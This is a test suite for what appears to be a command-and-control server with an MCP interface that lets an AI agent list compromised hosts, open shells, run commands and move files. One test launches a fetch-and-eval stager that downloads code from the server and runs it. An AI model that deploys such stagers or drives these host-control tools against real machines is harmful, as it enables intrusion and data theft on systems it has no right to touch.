import { describe, it, before, after } from "node:test";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { StreamableHTTPClientTransport } from "@modelcontextprotocol/sdk/client/streamableHttp.js";
import { StdioClientTransport } from "@modelcontextprotocol/sdk/client/stdio.js";

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function waitForServer(baseUrl, timeout = 10000) {
  const start = Date.now();
  return new Promise((resolve, reject) => {
    const tryFetch = async () => {
      try {
        const res = await fetch(`${baseUrl}/login`);
        if (res.status === 200) return resolve();
      } catch {}
      if (Date.now() - start > timeout) return reject(new Error("server did not start"));
      setTimeout(tryFetch, 100);
    };
    tryFetch();
  });
}

async function waitFor(fn, timeout = 8000, label = "condition") {
  const start = Date.now();
  while (Date.now() - start < timeout) {
    const value = await fn();
    if (value) return value;
    await sleep(150);
  }
  throw new Error(`timed out waiting for ${label}`);
}

function parseResult(res) {
  const text = (res.content || []).filter((c) => c.type === "text").map((c) => c.text).join("\n");
  try {
    return JSON.parse(text);
  } catch {
    return text;
  }
}

describe("MCP server", () => {
  let serverProc;
  let baseUrl;
  let client;
  let tmpDir;
  let payloadProc;
  const port = 21000 + Math.floor(Math.random() * 1000);

  before(async () => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "rsl-mcp-test-"));
    baseUrl = `http://127.0.0.1:${port}`;
    serverProc = spawn(process.execPath, ["server.js"], {
      cwd: root,
      env: {
        ...process.env,
        PORT: String(port),
        HOST: "127.0.0.1",
        AUTH_USER: "test",
        AUTH_PASS: "test",
        AUTH_SECRET: "test-secret",
        API_TOKEN: "apitok",
        BUILD_TOKEN: "buildtok",
        ENABLE_TCP: "false",
        ENABLE_TLS: "false",
        ENABLE_WEBSHELL: "false",
        ENABLE_MUX: "true",
        ENABLE_MCP: "true",
      },
      stdio: ["ignore", "pipe", "pipe"],
    });
    await waitForServer(baseUrl);

    client = new Client({ name: "test-client", version: "1.0.0" });
    await client.connect(new StreamableHTTPClientTransport(new URL(`${baseUrl}/mcp`), {
      requestInit: { headers: { Authorization: "Bearer apitok" } },
    }));
  });

  after(async () => {
    if (client) await client.close();
    if (payloadProc) payloadProc.kill("SIGKILL");
    if (serverProc) serverProc.kill("SIGKILL");
    if (tmpDir) fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("requires API_TOKEN and rejects non-POST requests", async () => {
    const unauth = await fetch(`${baseUrl}/mcp`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
    });
    assert.equal(unauth.status, 401);
    const get = await fetch(`${baseUrl}/mcp`, { headers: { "x-api-token": "apitok" } });
    assert.equal(get.status, 405);
  });

  it("lists host control tools and payload snippets", async () => {
    const { tools } = await client.listTools();
    const names = tools.map((t) => t.name);
    for (const expected of ["list_hosts", "open_shell", "run_command", "js_eval", "fs_list", "upload_file", "download_file", "get_payload_snippets"]) {
      assert.ok(names.includes(expected), `missing tool ${expected}`);
    }
    const snippets = parseResult(await client.callTool({ name: "get_payload_snippets", arguments: {} }));
    assert.ok(snippets.nodeUnix.includes("buildtok"));
    assert.ok(snippets.muxUrl.endsWith("/mux"));
  });

  it("controls a live host: run_command, js_eval, fs_list, upload_file, download_file", async () => {
    payloadProc = spawn(process.execPath, ["-e", `fetch('${baseUrl}/dl/jsh?token=buildtok').then(r=>r.text()).then(eval)`], {
      cwd: root,
      env: { ...process.env },
      stdio: ["ignore", "ignore", "pipe"],
    });
    const host = await waitFor(async () => {
      const res = parseResult(await client.callTool({ name: "list_hosts", arguments: {} }));
      return res.hosts.find((h) => h.runtime === "node");
    }, 8000, "node host");

    const cmd = parseResult(await client.callTool({
      name: "run_command",
      arguments: { hostId: host.id, command: "echo mcp_$((20 + 22))" },
    }));
    assert.equal(cmd.exitCode, 0);
    assert.match(cmd.output, /mcp_42/);

    const shell = parseResult(await client.callTool({
      name: "open_shell",
      arguments: { hostId: host.id, command: "js" },
    }));
    assert.ok(shell.sessionId);
    const evaluated = parseResult(await client.callTool({
      name: "js_eval",
      arguments: { sessionId: shell.sessionId, code: "globalThis.mcpVal = 6 * 7; mcpVal" },
    }));
    assert.equal(evaluated.output, "42");

    const listed = parseResult(await client.callTool({
      name: "fs_list",
      arguments: { hostId: host.id, path: tmpDir },
    }));
    assert.ok(Array.isArray(listed.entries));

    const target = path.join(tmpDir, "uploaded.txt");
    const uploaded = parseResult(await client.callTool({
      name: "upload_file",
      arguments: { hostId: host.id, path: target, content: "hello from mcp" },
    }));
    assert.equal(uploaded.ok, true);
    assert.equal(fs.readFileSync(target, "utf8"), "hello from mcp");

    const downloaded = parseResult(await client.callTool({
      name: "download_file",
      arguments: { hostId: host.id, path: target, encoding: "utf8" },
    }));
    assert.equal(downloaded.content, "hello from mcp");
  });

  it("exposes the same tools through the stdio bridge", async () => {
    const stdioClient = new Client({ name: "stdio-test", version: "1.0.0" });
    await stdioClient.connect(new StdioClientTransport({
      command: process.execPath,
      args: ["mcp/stdio.js"],
      cwd: root,
      env: { ...process.env, RSL_URL: baseUrl, RSL_TOKEN: "apitok" },
    }));
    try {
      const { tools } = await stdioClient.listTools();
      assert.ok(tools.some((t) => t.name === "run_command"));
      const res = parseResult(await stdioClient.callTool({ name: "list_hosts", arguments: {} }));
      assert.ok(res.hosts.some((h) => h.runtime === "node"));
    } finally {
      await stdioClient.close();
    }
  });
});
